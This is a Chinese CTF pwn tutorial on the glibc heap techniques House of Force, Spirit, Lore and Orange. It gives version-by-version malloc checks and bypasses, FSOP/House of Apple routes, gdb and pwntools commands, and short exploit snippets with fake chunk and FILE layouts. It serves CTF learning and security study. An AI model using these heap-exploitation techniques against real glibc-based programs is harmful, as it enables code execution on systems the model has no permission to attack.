---
title: "CTF Pwn - 经典 House of 系列逐条实战"
categories: ["pwn"]
topics:
  - "House of Force：top size 改写与负偏移分配"
  - "House of Spirit：fastbin 伪造与对齐/越界检查"
  - "House of Lore：smallbin 双向链劫持"
  - "House of Orange：无 free 的 top 收缩与 FSOP"
  - "glibc 2.23–2.41 的逐版本断言与绕过"
signals:
  - "checksec 显示 Partial/Full RELRO、菜单为 malloc/free/edit/show 的堆题"
  - "libc 版本串出现 'GNU C Library (Ubuntu GLIBC 2.23' 或 2.27/2.31/2.35"
  - "错误输出 'malloc(): corrupted top size'"
  - "错误输出 'free(): invalid next size (fast)'"
  - "错误输出 'malloc(): smallbin double linked list corrupted'"
  - "程序没有任何 free 调用，但能 malloc 任意大小并与 top chunk 相邻"
  - "二进制或 libc 中出现 __malloc_hook / __free_hook / _IO_list_all 符号"
load_when: "目标是 glibc 堆题，出现 top chunk 相邻溢出、无 free 调用、hook 相关符号，或需要用老 House 技巧绕过 2.23–2.35 的检查时加载本文"
---

# CTF Pwn - 经典 House of 系列逐条实战

> **适用版本**：glibc 2.23–2.41；Force 在 2.29 被 top size 检查阻断，Orange 的 FSOP 分支在 2.24/2.28/2.34/2.35 逐次变形
> **最后更新**：2026-12-13
> **覆盖**：Force/Spirit/Lore/Orange 四条路线、逐版本断言位置与绕过、触发链与失败分支、pwntools 模板
> **参考**：glibc malloc.c、glibc Wiki MallocInternals、how2heap、ctf-wiki、libc-database

**目录**

- [识别与 Triage](#识别与-triage)
- [核心知识点](#核心知识点)
- [攻击链与解题流程](#攻击链与解题流程)
- [常见变体与绕过](#常见变体与绕过)
- [工具与脚本模板](#工具与脚本模板)
- [易错点与验证](#易错点与验证)
- [进阶方向](#进阶方向)
- [参考来源](#参考来源)

## 识别与 Triage

### 判读信号

- 菜单同时出现 malloc/free/edit/show 且 edit 没有长度校验 → 先按堆溢出处理，量出 chunk 到 top 的距离再选 house。
- `checksec` 显示 No canary + Partial RELRO + 无 PIE → 不必上 house，GOT 覆写或栈溢出更短。
- libc 版本严格为 2.23/2.25 → 四套 house 全部可用，优先选最短的 Force 或 Orange。
- libc 版本 ≥ 2.26 → 出现 tcache，任何 free 的 chunk 会先被 tcache 截走，Lore/Orange 之前必须先处理 tcache。
- libc 版本 ≥ 2.29 且能写 top->size → Force 基本判死，直接看能否改 smallbin（Lore）或走无 free 的 Orange。
- libc 版本 ≥ 2.34 → `__malloc_hook`、`__free_hook` 符号已从 libc 删除，任何以 hook 为终点的链都要换 FSOP/exit funcs。
- 程序从不调用 free 但可以 malloc 任意大小 → 只有 Orange 及其后续 FSOP 变体可用，这是该路线存在的唯一理由。
- 报错 `malloc(): corrupted top size` → 已经撞上 2.29 的 `size > av->system_mem` 检查（在 `_int_malloc` 的 use_top 分支）。
- 报错 `free(): invalid next size (fast)` → Spirit 的 fake chunk 顶部越界检查不过，next chunk 的 size 字段不在 `2*SIZE_SZ ~ av->system_mem`。
- 报错 `malloc(): smallbin double linked list corrupted` → Lore 的 `bck->fd == victim` 检查不过，fake chunk 的 fd 没有指回真正的 victim。
- `abi` 里能看到 `_IO_list_all`、`_IO_str_jumps`、`_IO_wfile_jumps` → 明确指向 FSOP 分支，不用考虑 hook。
- 目标 libc ≤ 2.33 且能任意地址写 → 应先试 tcache poisoning 直接写 hook，house 只作为写原语的替代。

### 决策分叉

- 看到溢出紧贴 top chunk → 先量 `top_user - overflow_buf` 距离，距离可控就走 Force。
- 看到栈上/全局有可控 buffer 且存在 `free(ptr)` → 走 Spirit，把该区域伪造成 fastbin chunk。
- 看到 UAF 或任意写能改 smallbin chunk 的 bk → 走 Lore，准备两块 fake chunk。
- 看到无 free + 可缩 top → 走 Orange，注意 `sysmalloc` 断言的页对齐要求。
- 看到 glibc ≥ 2.28 且 Orange → 放弃 `_IO_str_jumps`，直接研究 `_IO_wfile_jumps`/House of Apple。
- 看到 glibc ≥ 2.34 → 放弃所有 hook 目标，改 `_IO_list_all` 起始的 FSOP 或 `__exit_funcs`。
- 看到 `setvbuf`+`abort` 或程序调用 `exit()` → FSOP 的触发点稳定，优先于需要 `main` 返回的路线。

### 补测清单（命中即止）

1. 版本：`./libc.so.6`、`strings -a libc.so.6 | grep 'GNU C Library'`、`ldd --version`。
2. 断言：`strings -a libc.so.6 | grep -E 'corrupted top size|smallbin double linked|invalid next size'`，字符串存在即检查存在。
3. 符号：`readelf -sW libc.so.6 | grep -E '__malloc_hook|__free_hook|_IO_list_all|_IO_wfile_jumps'`。
4. 距离：gdb 里 `p/x &((struct malloc_chunk*)((char*)&main_arena.top - 0x10))->size`、`p/x main_arena.system_mem`。
5. 尺寸：确认 edit 的实际可写上限（`strncpy` 会补零，`read` 不会），差 1 字节就能决定 fake chunk 的 size 放在哪。
6. 触发：`objdump -d ./pwn | grep -E 'call.*abort|call.*exit'` 判断有没有现成的 FSOP 触发点。

## 核心知识点

### House of Force：top size 改写与负偏移分配

- 前提只有一个：能覆盖 top chunk 的 `size` 字段（通常是紧邻 top 的堆溢出 8 字节），不需要 free、不需要泄漏。
- top 的 size 在 `heap_base + (top_off) + 8`，把该 qword 写成 `0xffffffffffffffff`，则 `_int_malloc` 的 use_top 分支里 `size >= nb + MINSIZE` 恒真。
- 目标分配靠 `remainder = chunk_at_offset(victim, nb)`，`av->top = remainder`，所以让 `nb = target - 0x10 - top` 就能把 top 挪到目标前 0x10。
- `request2size()` 是 `(req + SIZE_SZ + MALLOC_ALIGN_MASK) & ~MALLOC_ALIGN_MASK`，负数请求按无符号回绕后得到一个小 nb，因此 `req = (target - top - 0x10) & 0xffffffffffffffff` 可以直接作为参数。
- 第一次 `malloc(req)` 不返回目标，只是把 `av->top` 挪过去；第二次 `malloc(0x??)` 才拿到目标地址。
- glibc 2.29 起 use_top 增加 `if (__glibc_unlikely (size > av->system_mem)) malloc_printerr ("malloc(): corrupted top size")`，`-1` 的 size 立刻被抓。
- 绕过思路：把 top size 限制在 `av->system_mem`（默认 0x21000，即 135168）以内，这样只能覆盖 top 下方约 128KB，够不到 libc 的 hook，只能在堆内做文章。
- 2.34 起 `__malloc_hook/__free_hook` 已删除，Force 的经典终点消失，2.34–2.41 只剩"受限堆内 Force"。
- 改写 size 时不要动 `prev_size`，且新 size 末位保持 1（PREV_INUSE），否则后续 free 会走 `invalid next size`。
- 验证：gdb 里 `p/x main_arena.top` 必须正好等于 `target - 0x10`，多 0x10 或少 0x10 都是偏移算错。

```python
# 已知 top 用户区地址 top_user 与目标 target（都来自同一 libc/heap）
nb  = (target - 0x10 - top_user) & 0xffffffffffffffff   # 传给 malloc 的请求
p.sendlineafter(b'> ', b'1')                            # 第一次：挪 top
p.sendlineafter(b'size', str(nb & 0xffffffff).encode())
# 之后 top 已等于 target-0x10，第二次 malloc 返回 target
```

### House of Spirit：fastbin 伪造与对齐/越界检查

- 本质是把一块"能写"的内存（栈、BSS、可控堆块）伪造成 fastbin chunk，再 `free()` 进 fastbin，下一轮 `malloc` 拿回来即可写该区域。
- 指针必须 16 字节对齐，否则 `_int_free` 里 `misaligned_chunk(p)` 命中，报 `free(): invalid pointer`。
- size 必须落在 fastbin 范围：64 位是 0x20–0x80（`global_max_fast` 默认 0x80），且 `fastbin_index(chunksize(p))` 必须与 `p` 的地址推出的 index 一致，否则 `free(): invalid size`。
- 还需要 `chunk_at_offset(p, size)` 处的 size 字段满足 `> 2*SIZE_SZ` 且 `< av->system_mem`，否则 `free(): invalid next size (fast)`。
- 典型栈布局：`[0x00]=prev_size`、`[0x08]=0x71`，用户数据填到 `p+0x70`，再放 `next.prev_size/p+0x78` 的 size=0x71 让越界检查通过。
- 拿回来时 `malloc(0x68)` 返回 `p+0x10`，正好覆盖栈上的返回地址区域，直接接 ROP。
- 2.26 起 tcache 存在，`free` 先进 tcache；若只想"取回同一块"，tcache 反而更省事，不必填满。
- 2.32 起 fastbin 的 fd 被 safe-linking（`PROTECT_PTR(&p->fd, old)`）编码，单次 free→malloc 仍成立，因为 fd 是 free 自己写的；若手工伪造 fd 做链式攻击，须先泄露 heap 基址。
- 终点放在 libc 时，经典位置是 `__malloc_hook - 0x23`：该地址的 size 字段常落在 `0x7f` 上，可解释成 0x70 的 fastbin；但 2.34 起该符号已不存在。

```c
/* 伪代码：栈上伪造 0x70 的 fastbin chunk，随后 free(ptr) */
char buf[0x80];
*(size_t*)(buf + 0x00) = 0;      /* prev_size */
*(size_t*)(buf + 0x08) = 0x71;   /* size | PREV_INUSE */
*(size_t*)(buf + 0x70) = 0;      /* next chunk prev_size */
*(size_t*)(buf + 0x78) = 0x71;   /* next chunk size，必须在 0x10 ~ system_mem */
```

### House of Lore：smallbin 双向链劫持

- 目标是让 `malloc` 返回一块不在任何 bin 里的 fake chunk。smallbin 范围 0x20–0x3f0（64 位），`idx = smallbin_index(nb)`。
- 先释放两个同尺寸 chunk：先 free A 再 free B，B 成为 `last(bin)`，即 `bin->bk == B`；随后用 UAF/溢出把 `B->bk` 改成 fake1。
- `_int_malloc` 取 `victim = last(bin)`、`bck = victim->bk`，强制校验 `bck->fd == victim`，所以必须 `fake1->fd = B`。
- 第一次 `malloc` 返回 B，并把 `bin->bk = fake1`、`fake1->fd = bin->fd`（即 `bin` 地址）。
- 第二次 `malloc` 时 `victim = fake1`，`bck = fake1->bk = fake2`，要求 `fake2->fd == fake1`；通过后返回 fake1 的用户区。
- 因此需要**两块** fake chunk，且都在可写内存（栈/BSS），第二块只为满足第二次的 `bck->fd` 校验。
- 还会校验 `victim->size`：必须 `> 2*SIZE_SZ` 且 `<= av->system_mem`，fake chunk 的 size 字段要写成目标 bin 的尺寸。
- 2.26 起 tcache 会先截走 free 的 chunk，必须先把对应 tcache bin 填满（默认 7 个）才能让 chunk 落进 smallbin。
- safe-linking（2.32）只编码 tcache/fastbin 的 fd，smallbin 的 `fd/bk` 仍是明文指针，所以 Lore 不受影响。
- 验证：`p main_arena.bins[idx]` 的 bk 指向 fake1，且 fake1 的 fd 被改写成 `bin` 地址，才算链路正确。

```python
# fake1 满足 bck->fd == victim；fake2 满足第二轮的 bck->fd == fake1
fake1 = p64(0) + p64(0x101) + p64(victim_b) + p64(fake2_addr)   # fd = B, bk = fake2
fake2 = p64(0) + p64(0x101) + p64(fake1_addr) + p64(0)          # fd = fake1
# 然后把 B->bk 覆写成 fake1_addr，随后 malloc(0xf0) 两次
```

### House of Orange：无 free 的 top 收缩与 FSOP

- 全流程不调用 `free`：先把 top 的 size 改小，再申请一个大于它的块，`sysmalloc` 会把旧 top 当成 free chunk 放进 unsorted bin。
- `sysmalloc` 的断言要求：`old_size >= MINSIZE`、`prev_inuse(old_top)` 为真、且 `old_top + old_size` 页对齐（`(old_end & 0xfff) == 0`），否则直接 `sysmalloc: Assertion ... failed`。
- 页对齐约束意味着只能把 top 缩小整数个 0x1000：若 `top = heap_base + 0x20`，可把 size 写成 `0xfe0`（末位补 1 得 0xfe1），此时 `old_end = heap_base + 0x1000`。
- 旧 top 进 unsorted bin 后，改它的 `bk = _IO_list_all - 0x10`；下一次 `malloc` 走 unsorted bin 取出，执行 `bck->fd = unsorted_chunks(av)`，即把 `_IO_list_all` 写成 `unsorted_chunks(av)`。
- `unsorted_chunks(av)` 的数值依赖版本：2.23 是 `main_arena + 0x58`，2.27 起 `malloc_state` 增加 `have_fastchunks`，变成 `main_arena + 0x60`。
- 触发点是 `abort()` → `_IO_flush_all_lockp`：遍历 `_IO_list_all`，对每个 fp 要求 `fp->_mode <= 0 && fp->_IO_write_ptr > fp->_IO_write_base`，随后 `_IO_OVERFLOW(fp, EOF)` 调 `vtable->__overflow`。
- 2.23：vtable 可以指向堆上伪造的 `_IO_FILE_plus`，`__overflow` 填 `system`，`_IO_write_base` 放 `/bin/sh` 字符串地址，2.23 的 `_IO_vtable_check` 还不存在。
- 2.24 起加入 `_IO_vtable_check`，vtable 必须落在 `__libc_IO_vtables` 段内，堆上伪造 vtable 会 `corrupted vtable`；改用 `_IO_str_jumps`，靠 `_s._allocate_buffer`/`_s._free_buffer` 间接调用。
- 2.28 移除了 `_IO_str_overflow`/`_IO_str_finish` 对 `_s._allocate_buffer`/`_s._free_buffer` 的函数指针调用，`_IO_str_jumps` 路线失效。
- 2.29–2.33：用 `_IO_wfile_jumps` + 伪造 `_wide_data`（`_IO_FILE` 偏移 0xa0），由 `_IO_WDOALLOCATE` 走到 `_wide_data->_wide_vtable->__doallocate`。
- 2.34 删除 hook 不影响 FSOP；2.35 之后常用 House of Apple 2（`_IO_wfile_overflow` → `_wide_vtable->__doallocate = system`）。
- `_IO_FILE` 64 位关键字段：`_flags 0x0`、`_IO_write_base 0x20`、`_IO_write_ptr 0x28`、`_chain 0x68`、`_wide_data 0xa0`、`_mode 0xc0`、`vtable 0xd8`，结构总长 0xe0（`_IO_FILE_plus`）。

```c
/* 先收缩 top：把 (top+8) 写成页对齐的 size，然后在同一 chunk 上写 fake FILE */
size_t *top_size = (size_t *)(top + 8);
*top_size = 0xfe1;                  /* heap_base+0x20 时，使 top+0xfe0 落在页首 */
malloc(0x1000);                     /* 触发 sysmalloc，旧 top 进 unsorted bin */
```

### 版本依赖与断言总表

| 技巧 | 关键检查位置 | 生效区间 | 失效起点 | 绕过/替代 |
|---|---|---|---|---|
| House of Force | `_int_malloc` use_top 的 `size > av->system_mem` | ≤ 2.28 | 2.29 | 把 top size 压到 ≤ system_mem，只打堆内 |
| House of Spirit | `misaligned_chunk` / `fastbin_index` / `next size` | 全版本 | — | 对齐、尺寸、next chunk size 三件套摆对 |
| House of Lore | `bck->fd != victim` | 全版本 | — | 两块 fake chunk，fd 分别指回 victim/fake1 |
| Lore 进 bin 前的 tcache | tcache 先于 smallbin 收 chunk | — | 2.26 起截胡 | 先把对应 tcache bin free 满 7 个 |
| Orange 原版 vtable | `_IO_vtable_check` | ≤ 2.23 | 2.24 | 改用 `_IO_str_jumps` |
| Orange str_jumps | `_IO_str_finish` 的函数指针 | 2.24–2.27 | 2.28 | 改 `_IO_wfile_jumps`/House of Apple |
| hook 终点 | `__malloc_hook`/`__free_hook` 符号 | ≤ 2.33 | 2.34 | `_IO_list_all` FSOP、`__exit_funcs` |
| 任意地址分配 | `__malloc_hook-0x23` 的 `0x7f` size | ≤ 2.33 | 2.34 | 换 tcache 目标或 FSOP |

## 攻击链与解题流程

### Step 1 定版本与断言集合

**目的**：先确认哪几条 house 还活着，避免写完脚本才发现断言在 2.29 就被堵死。
**命令**：`strings -a ./libc.so.6 | grep -E 'GNU C Library|corrupted top size|smallbin double linked'`；`readelf -sW ./libc.so.6 | grep -E '__malloc_hook|__free_hook|_IO_wfile_jumps'`。
**失败分支**：题目不给 libc 时，用 `malloc_usable_size` 的行为差异 + 报错原文反推版本；仍无法确认就按 2.31 做最坏假设，先试 tcache 路线。

### Step 2 量溢出偏移与 top 距离

**目的**：得到 `overflow_buf → top->size` 的精确字节数，以及 top 相对堆基址的偏移。
**命令**：`cyclic 0x100` 触发崩溃后 `p (char*)$rsp`；gdb 里 `p/x main_arena.top`、`p/x &((struct malloc_chunk*)(main_arena.top))->size`、`p/x main_arena.system_mem`。
**失败分支**：溢出被 `strncpy` 的补零截断时，改用 UAF 写 size，或把溢出点换到 `edit` 的越界写。

### Step 3 选路线并摆 fake 结构

**目的**：按 Step 1/2 的结果，在 Force/Spirit/Lore/Orange 中选定一条，并把 fake chunk 的所有检查字段一次摆对。
**命令**：`p/x (char*)&__malloc_hook - (char*)main_arena.top` 判断距离是否在 `system_mem` 内；Spirit 用 `p/x $rsp` 取栈地址，Lore 用 `p main_arena.bins[0x??]` 确认 bin 头。
**失败分支**：距离超过 `system_mem` 而版本 ≥ 2.29 → Force 作废，转 Lore；没有可写栈地址 → Spirit 改打 BSS。

### Step 4 写入目标并精确触发

**目的**：让下一次 `malloc`/`free`/`abort` 真的走到被改写的位置，而不是提前被别的检查拦下。
**命令**：`gdb -ex 'b _int_malloc' -ex 'b _int_free' -ex 'b _IO_flush_all_lockp' -ex run ./pwn`；在 `malloc_printerr` 上下断点看 `errstr`。
**失败分支**：崩在 `malloc_printerr` → 回 Step 1 查是哪条断言，按总表换路线；崩在 `_IO_vtable_check` → vtable 不在 `__libc_IO_vtables` 内。

### Step 5 落 shell 或 ORW

**目的**：把控制流换成读 flag 的能力，并处理沙箱、one_gadget 约束、栈对齐。
**命令**：`one_gadget ./libc.so.6` 对比 constraints；`seccomp-tools dump ./pwn` 看是否只允许 open/read/write；失败时用 `ROPgadget --binary ./libc.so.6 --only 'pop|ret'` 找 `pop rdi; ret` 补 ret 对齐。
**失败分支**：`system` 崩在 `movaps` → 链首补一个 `ret`；seccomp 禁 execve → 改 ORW 并确认 `open` 与 `openat` 的编号。

## 常见变体与绕过

- **受限 Force（2.29+）**：top size 被压到 `system_mem` 内，只能改堆内邻近结构；判据是 `malloc(): corrupted top size` 消失但目标仍落在 top 下方 128KB 内。
- **Spirit 打栈**：fake chunk 放在栈上缓冲区，free 后 malloc 拿回同一地址覆盖返回地址；判据是 `p/x $rsp` 与 fake chunk 的差值稳定。
- **Spirit 打 libc**：目标 `__malloc_hook-0x23`，借该处现成的 `0x7f` 当 size；判据是 `x/2gx __malloc_hook-0x23` 的第二 qword 末字节为 0x7f。
- **Lore 单 fake 变体**：只伪造一块，靠 `bin->bk` 直接指向它以在第二次 malloc 成功；判据是第一次 malloc 后 `p main_arena.bins[idx].bk` 等于 fake 地址。
- **Orange + unsorted bin attack**：不依赖 vtable，只把 `_IO_list_all` 写成 main_arena 内部地址；判据是 `p &_IO_list_all` 的值落在 `main_arena+0x60` 附近。
- **Orange + `_IO_str_jumps`（2.24–2.27）**：vtable 用 libc 内的合法段，靠 `_s._allocate_buffer` 调 system；判据是崩溃点从 `_IO_vtable_check` 变成 `_IO_str_overflow`。
- **Orange + `_IO_wfile_jumps`（2.29–2.33）**：伪造 `_wide_data` 与 `_wide_vtable`；判据是 `_IO_WDOALLOCATE` 处的间接调用落到 system。
- **House of Apple 2（2.35+）**：`_IO_wfile_overflow` 路径 + `__doallocate = system`；判据是 `_IO_wfile_overflow` 之后 `r12/rbx` 指向 fake FILE。
- **2.34+ 的 hook 替代**：改打 `__exit_funcs`/`tls_dtor_list`；判据是 `exit` 时 `__run_exit_handlers` 的 `flavor` 分支被走到。
- **tcache 前缀版**：2.26+ 直接用 tcache poisoning 完成同样的任意写，比 house 短；判据是 `tcache->entries[idx]` 被改成目标地址。

## 工具与脚本模板

- `pwn checksec ./pwn`：一次看 RELRO/Canary/NX/PIE，决定要不要走 house。
- `./libc.so.6`：直接运行 libc 打印版本，比 strings 更可靠。
- `strings -a libc.so.6 | grep -E 'corrupted top size|smallbin double linked|invalid next size'`：断言是否存在。
- `readelf -sW libc.so.6 | grep -E '__malloc_hook|__free_hook|_IO_list_all|_IO_wfile_jumps|_IO_str_jumps'`：确认目标符号。
- `gdb -q ./pwn -ex 'p &main_arena' -ex 'p main_arena.system_mem' -ex 'p main_arena.top'`：拿运行时布局。
- pwndbg 的 `bins`、`vis_heap_chunks`、`heap`、`top_chunk`：核对 fake chunk 是否真的挂进 bin。
- `one_gadget ./libc.so.6`：列出 execve 调用点与 constraints（`[rsp+0x??] == NULL` 之类）。
- `seccomp-tools dump ./pwn`：确认是否只能 ORW。
- `ROPgadget --binary ./libc.so.6 --only 'pop|ret|syscall'`：找 `pop rdi; ret`、`pop rsi; ret`。
- `patchelf --set-interpreter ./ld.so --set-rpath . ./pwn`：本地复现远端 glibc。
- `pwninit`：自动修 interpreter/rpath 并生成 exploit 模板。
- `libc-database` 的 `./find printf 260`、`./get`：按泄露的末三位反查 libc。
- `glibc-all-in-one` 的 `download 2.31-0ubuntu9.9`：拿对应版本的 libc + ld。
- `how2heap` 仓库 `make` 后逐个跑：对照本机版本观察每条 house 在哪一步报错。

```python
#!/usr/bin/env python3
# pip install pwntools；依赖题目提供的 libc
from pwn import *
context.binary = elf = ELF('./pwn')
libc = ELF('./libc.so.6')
p = process('./pwn')

def add(i, size, data=b''):
    p.sendlineafter(b'> ', b'1')
    p.sendlineafter(b'idx', str(i).encode())
    p.sendlineafter(b'size', str(size).encode())
    if data:
        p.sendafter(b'data', data)

def free(i):
    p.sendlineafter(b'> ', b'2')
    p.sendlineafter(b'idx', str(i).encode())

# 1) 泄露 -> 2) 按版本选 house -> 3) 触发 -> 4) shell
p.recvuntil(b'> ')
gdb.attach(p, 'b _int_malloc\nb _int_free') if args.GDB else None
p.interactive()
```

## 易错点与验证

| 现象 | 原因 | 对策 |
|---|---|---|
| `free(): invalid pointer`（Spirit） | fake chunk 指针未 16 对齐 | 把地址对齐到 `0x...0`，栈上取地址后 `& ~0xf` |
| `free(): invalid next size (fast)` | `p+size` 处的 size 不在 `0x10~system_mem` | 在 `p+size` 放一个合法 size（如 0x71） |
| `malloc(): corrupted top size` | 2.29+ 的 `size > system_mem` | 缩小 top size 到 ≤ system_mem，或换 Lore/Orange |
| `malloc(): smallbin double linked list corrupted` | fake1 的 fd 没指回真 victim | 按 `fake1->fd = B`、`fake2->fd = fake1` 重摆 |
| `_IO_vtable_check` 直接 abort | vtable 指向堆上伪造结构 | 改指 `_IO_str_jumps` 或 `_IO_wfile_jumps` |
| 2.27+ 的 chunk 没进 smallbin | 被 tcache 抢先收走 | 先 free 满 7 个同尺寸 chunk |
| `__malloc_hook` 找不到符号 | 2.34 起已删除 | 改 `_IO_list_all` 的 FSOP 或 exit funcs |
| 到 system 时 `movaps` 崩 | 进入函数时 `rsp % 16 != 8` | 链首补一个 `ret` 或调整 pop 数量 |

- 验证：gdb 里 `p/x main_arena.top` 与 `target-0x10` 完全相等，才算 Force 的偏移算对。
- 验证：Spirit 的 `free` 之后 `p main_arena.fastbinsY[idx]` 等于 fake 地址，且 `malloc` 返回同一地址，才算链路成立。
- 验证：Lore 第一次 malloc 后 `p main_arena.bins[idx].bk` 等于 fake1，第二次 malloc 的返回值等于 `fake1+0x10`，才算两块 fake 都摆对。
- 验证：崩溃点必须落在 `_IO_flush_all_lockp` 里的 `_IO_OVERFLOW`，而不是 `_IO_vtable_check`，才算 FSOP 走通。
- 验证：`info registers rax` 在 syscall 前等于 59（execve），且 `rdi` 指向的字符串以 `\x00` 结尾，才算参数正确。

## 进阶方向

- 复现 House of Einherjar：单字节溢出清 PREV_INUSE，构造 back-consolidate，观察 2.23/2.31/2.35 的 `unlink_chunk` 校验差异。
- 写一套按版本自动选择 FSOP 分支的脚本：用 `strings`/`readelf` 探测 `_IO_str_jumps`、`_IO_wfile_jumps`、`_wide_data` 可用性。
- 用 `how2heap` 的每个用例在同一 libc 上跑一遍，记录第一条失败的 `malloc_printerr` 与源码行号，形成断言索引。
- 调查 2.35–2.41 的 `_IO_wfile_underflow` 校验（House of Apple 3）与 `_IO_wfile_jumps` 的可达性变化。
- 研究 `__exit_funcs` 的 `PTR_MANGLE`（`rol(ptr ^ guard, 17)`）在 2.34+ 的绕过条件与 guard 泄露方式。
- 用 tcache key（2.29+）与 safe-linking 泄露 heap 基址，替代老 house 的"必须已有 leak"前提。
- 在 2.39+ 上验证 `_IO_list_all` 仍可写且 `_IO_flush_all_lockp` 的条件是否变化，记录实测结论。

## 参考来源

- glibc 源码 `malloc/malloc.c`（2.23–2.41 各分支）：https://elixir.bootlin.com/glibc/glibc-2.31/source/malloc/malloc.c （访问于 2026-12-13）
- glibc Wiki MallocInternals（chunk/bin/arena 字段与版本差异）：https://sourceware.org/glibc/wiki/MallocInternals （访问于 2026-12-13）
- how2heap（逐版本 PoC，含 house_of_force/spirit/lore/orange）：https://github.com/shellphish/how2heap （访问于 2026-12-13）
- glibc 官方手册（malloc 行为与符号说明）：https://www.gnu.org/software/libc/manual/ （访问于 2026-12-13）
- libc-database（按泄露末位反查 libc 版本）：https://github.com/niklasb/libc-database （访问于 2026-12-13）
- glibc-all-in-one（下载对应版本 libc/ld 复现）：https://github.com/matrix1001/glibc-all-in-one （访问于 2026-12-13）
- pwndbg（`bins`/`vis_heap_chunks` 等堆插件）：https://github.com/pwndbg/pwndbg （访问于 2026-12-13）
- pwntools 文档（tube/ELF/ROP 模板）：https://docs.pwntools.com/en/stable/ （访问于 2026-12-13）
- ctf-wiki 堆利用章节（中文索引，便于交叉核对）：https://ctf-wiki.org/pwn/linux/user-mode/heap/ptmalloc2/ （访问于 2026-12-13）
